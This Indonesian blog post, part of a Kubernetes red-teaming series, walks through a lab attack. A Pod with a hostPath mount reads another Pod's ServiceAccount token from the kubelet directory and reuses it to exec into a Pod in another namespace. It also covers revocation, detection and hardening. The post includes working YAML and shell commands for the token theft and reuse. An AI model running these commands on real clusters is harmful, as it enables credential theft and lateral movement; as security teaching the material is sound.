---
title: 'Kubernetes Red Teaming, Bagian 5: Satu Secret, Pod Berikutnya'
date: '2026-12-14'
tags: ['kubernetes', 'security', 'containers', 'red-team']
summary: 'Token ServiceAccount milik Pod lain bisa dibaca dari direktori kubelet, lalu dipakai untuk masuk ke namespace lain. Tanpa privileged, tanpa escape kernel, dan dengan cara mencabut token yang pasti.'
authors: ['default']
postLayout: PostLayout
draft: false
series: 'Kubernetes Red Teaming'
seriesPart: 5
---

Bagian 4 berhenti setelah membaca `kubelet.conf` dari mount `hostPath`. File itu
adalah identitas node. Kali ini targetnya lebih dekat ke korban: token
ServiceAccount milik Pod lain yang masih berjalan di worker yang sama. Tidak ada
`privileged`, tidak ada `setns()`, tidak ada `mount()` baru.

Semua perintah di bawah memakai cluster `redteam-lab` dan context
`kind-redteam-lab` dari Bagian 0, jadi identik di Windows, Linux, dan macOS.

```mermaid
sequenceDiagram
  participant K as kubelet
  participant S as sneak (lab)
  participant O as operator (host)
  participant A as API server
  participant T as target (team-b)
  K->>K: tulis token ke disk node
  S->>S: baca token team-b
  Note over S,O: token keluar (hostPath)
  O->>A: kubectl --token exec target
  A->>A: autentikasi SA team-b:bridge
  A->>T: create pods/exec
  T-->>O: shell di dalam target
  Note over K,T: Hapus Pod target = token berhenti berlaku
```

## Token sudah ditulis ke disk sebelum container berjalan

Kubelet menyimpan volume setiap Pod di direktori di bawah
`/var/lib/kubelet/pods/<UID>/volumes/`. Secara default, ServiceAccount admission
controller menambahkan volume projected bernama `kube-api-access-<suffix>`
yang berisi tiga file: `token`, `ca.crt`, dan `namespace`. Dokumentasi
[Managing Service Accounts](https://kubernetes.io/docs/reference/access-authn-authz/service-accounts-admin/)
menjelaskan bahwa token itu diambil lewat TokenRequest API, terikat pada Pod,
berumur sekitar satu jam, dan dirotasi kubelet sebelum habis.

Itu sebabnya serangan ini bukan soal menembus isolasi kernel. File kredensialnya
sudah ditaruh kubelet di filesystem node, dan Bagian 4 sudah membuktikan bahwa
filesystem itu terbaca lewat mount `hostPath` read-only. MITRE memetakan tiga
langkahnya secara terpisah:
[T1613 Container and Resource Discovery](https://attack.mitre.org/techniques/T1613/)
untuk mencari Pod dan namespace,
[T1552.001 Credentials In Files](https://attack.mitre.org/techniques/T1552/001/)
untuk membaca token dari file, dan
[T1550.001 Application Access Token](https://attack.mitre.org/techniques/T1550/001/)
untuk memakainya kembali lintas layanan. T1550.001 adalah satu-satunya teknik di
kolom Lateral Movement pada
[Matriks Containers MITRE](https://attack.mitre.org/matrices/enterprise/containers/).

## Lab: dua Pod di worker yang sama

Siapkan korban di namespace `team-b`. ServiceAccount `bridge` hanya boleh
membuat `pods/exec`, bukan membaca Secrets. Supaya file token korban memang
terlihat dari mount `sneak`, pin kedua Pod ke `redteam-lab-worker`:

```bash
kubectl delete pod sneak -n lab --ignore-not-found
kubectl apply --context kind-redteam-lab -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: sneak
  namespace: lab
spec:
  nodeName: redteam-lab-worker
  containers:
  - name: netshoot
    image: nicolaka/netshoot
    command: ["sleep", "infinity"]
    volumeMounts:
    - name: node-root
      mountPath: /host
      readOnly: true
  volumes:
  - name: node-root
    hostPath:
      path: /
      type: Directory
EOF
kubectl create namespace team-b
kubectl -n team-b create serviceaccount bridge
kubectl -n team-b create role exec-bridge --verb=create --resource=pods/exec
kubectl -n team-b create rolebinding exec-bridge --role=exec-bridge --serviceaccount=team-b:bridge
kubectl apply --context kind-redteam-lab -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: target
  namespace: team-b
spec:
  serviceAccountName: bridge
  nodeName: redteam-lab-worker
  containers:
  - name: netshoot
    image: nicolaka/netshoot
    command: ["sleep", "infinity"]
EOF
```

Cek keduanya dengan `kubectl get pod -n lab -o wide` dan
`kubectl get pod -n team-b -o wide`. Keduanya harus `Running` di node worker
yang sama. Kalau `sneak` masih berada di control-plane dari lab sebelumnya,
langkah delete di atas memastikan versi yang dipakai adalah yang sudah di-pin.

## Ambil token korban dari direktori kubelet

File `namespace` di direktori yang sama dipakai supaya token yang diambil benar
milik Pod di `team-b`, bukan token Pod sistem yang kebetulan ada di node:

```bash
kubectl exec -n lab sneak -- sh -c 'find /host/var/lib/kubelet/pods -path "*kube-api-access*/token" -type f | head'
TOKEN=$(kubectl exec -n lab sneak -- sh -c 'for d in /host/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/kube-api-access-*; do [ -f "$d/namespace" ] && grep -q team-b "$d/namespace" && cat "$d/token"; done')
echo ${#TOKEN}
```

Panjang token yang bukan nol berarti pembacaan berhasil. Identitas di dalam JWT
ini adalah `system:serviceaccount:team-b:bridge`. Ini bukan token
`foothold` dari Bagian 3, dan izinnya jauh lebih sempit.

## Pakai token itu untuk pindah Pod

Dari host latihan, kirim token sebagai bearer credential ke API server. Tidak
perlu kata sandi, tidak perlu login interaktif:

```bash
kubectl --context kind-redteam-lab --token="$TOKEN" -n team-b auth can-i --list
kubectl --context kind-redteam-lab --token="$TOKEN" -n team-b exec target -- id
kubectl --context kind-redteam-lab --token="$TOKEN" -n team-b get secrets
```

Baris kedua berhasil karena Role `exec-bridge` mengizinkan `create` pada
`pods/exec`. Baris ketiga gagal dengan `403`, dan itu bagian dari pelajaran:
token korban tidak otomatis membaca Secrets. Yang dipindahkan penyerang adalah
akses ke Pod, bukan hak admin cluster.

Sekarang coba cabut tokennya:

```bash
kubectl delete pod target -n team-b
kubectl --context kind-redteam-lab --token="$TOKEN" -n team-b exec target -- id
```

Perintah terakhir gagal. Dokumentasi Kubernetes menyatakan tidak ada mekanisme
pembatalan khusus untuk token TokenRequest; menghapus Pod itulah yang membuat
token berhenti berlaku. Token juga bisa kedaluwarsa sendiri, tetapi menghapus
Pod adalah satu-satunya tindakan yang bisa dilakukan operator dengan pasti
saat token dicurigai bocor.

## Kenapa tidak semua namespace ikut terbuka

[Dokumentasi Node Authorization](https://kubernetes.io/docs/reference/access-authn-authz/node/)
membatasi kubelet hanya pada operasi baca atas objek yang terkait dengan Pod
yang dijadwalkan ke node itu, termasuk Secrets, ConfigMap, dan PVC. Itu alasan
`nodeName` dipakai di lab: korban dan pencuri berbagi node, jadi file tokennya
berada di mount yang sama. Pod di node lain tidak ikut terbaca lewat jalur ini.
Node adalah blast radius-nya, bukan seluruh cluster.

## Sisi defender

[Good practices for Kubernetes Secrets](https://kubernetes.io/docs/concepts/security/secrets-good-practices/)
menyarankan enkripsi Secret di etcd, RBAC least privilege, dan audit atas
pembacaan banyak Secret secara bersamaan. Perlu diingat dua hal dari dokumen
yang sama: izin `list` pada Secret berarti membaca isinya, dan base64 bukan
enkripsi.

Untuk jalur spesifik ini, tambahkan `automountServiceAccountToken: false` pada
Pod yang tidak bicara ke API server supaya file token tidak dibuat. Pisahkan
tenant ke node atau pool berbeda supaya satu mount `hostPath` tidak melihat
kredensial workload lain. Awasi audit log untuk `pods/exec` dan pemakaian token
ServiceAccount dari alamat IP yang tidak biasa. MITRE mencatat deteksi AN0530
khusus untuk token ServiceAccount yang dipasang di container lalu dipakai ulang
lintas layanan.

## Uji pemahaman

<details>
<summary>Nama volume projected default untuk token ServiceAccount: <code>kube-api-access-&lt;suffix&gt;</code>, <code>var-lib-kubelet-pods</code>, atau <code>docker-engine-socket</code>?</summary>

**Jawaban: `kube-api-access-<suffix>`.** ServiceAccount admission controller
menambahkan volume itu berisi `token`, `ca.crt`, dan `namespace`.

</details>

<details>
<summary>Cara paling pasti mencabut token projected milik Pod: hapus RoleBinding korban, hapus Pod pemilik token, atau restart kubelet di node?</summary>

**Jawaban: hapus Pod pemilik token.** Token TokenRequest terikat pada Pod.
Dokumentasi Kubernetes menyebut penghapusan Pod sebagai cara membuat token itu
berhenti berlaku.

</details>

<details>
<summary>Ruang baca Node authorizer untuk Secrets: semua namespace di cluster, hanya namespace kube-system, atau Pod yang terikat ke node itu?</summary>

**Jawaban: Pod yang terikat ke node itu.** Node authorizer membatasi akses baca
kubelet pada objek yang terkait dengan Pod yang dijadwalkan ke node itu,
termasuk Secrets.

</details>

> [!NOTE]
> Sumber utama: [Node Authorization](https://kubernetes.io/docs/reference/access-authn-authz/node/),
> [Managing Service Accounts](https://kubernetes.io/docs/reference/access-authn-authz/service-accounts-admin/)
> untuk projected token dan pembatalan lewat penghapusan Pod, serta
> [Good practices for Kubernetes Secrets](https://kubernetes.io/docs/concepts/security/secrets-good-practices/).
> Tekniknya dipetakan di [MITRE T1550.001](https://attack.mitre.org/techniques/T1550/001/),
> [T1552.001](https://attack.mitre.org/techniques/T1552/001/), dan
> [T1613](https://attack.mitre.org/techniques/T1613/).

Token itu berhenti berlaku begitu Pod-nya dihapus. Satu-satunya yang tetap
harus dijaga adalah jejak audit bahwa token itu pernah dipakai dari luar Pod
pemiliknya.
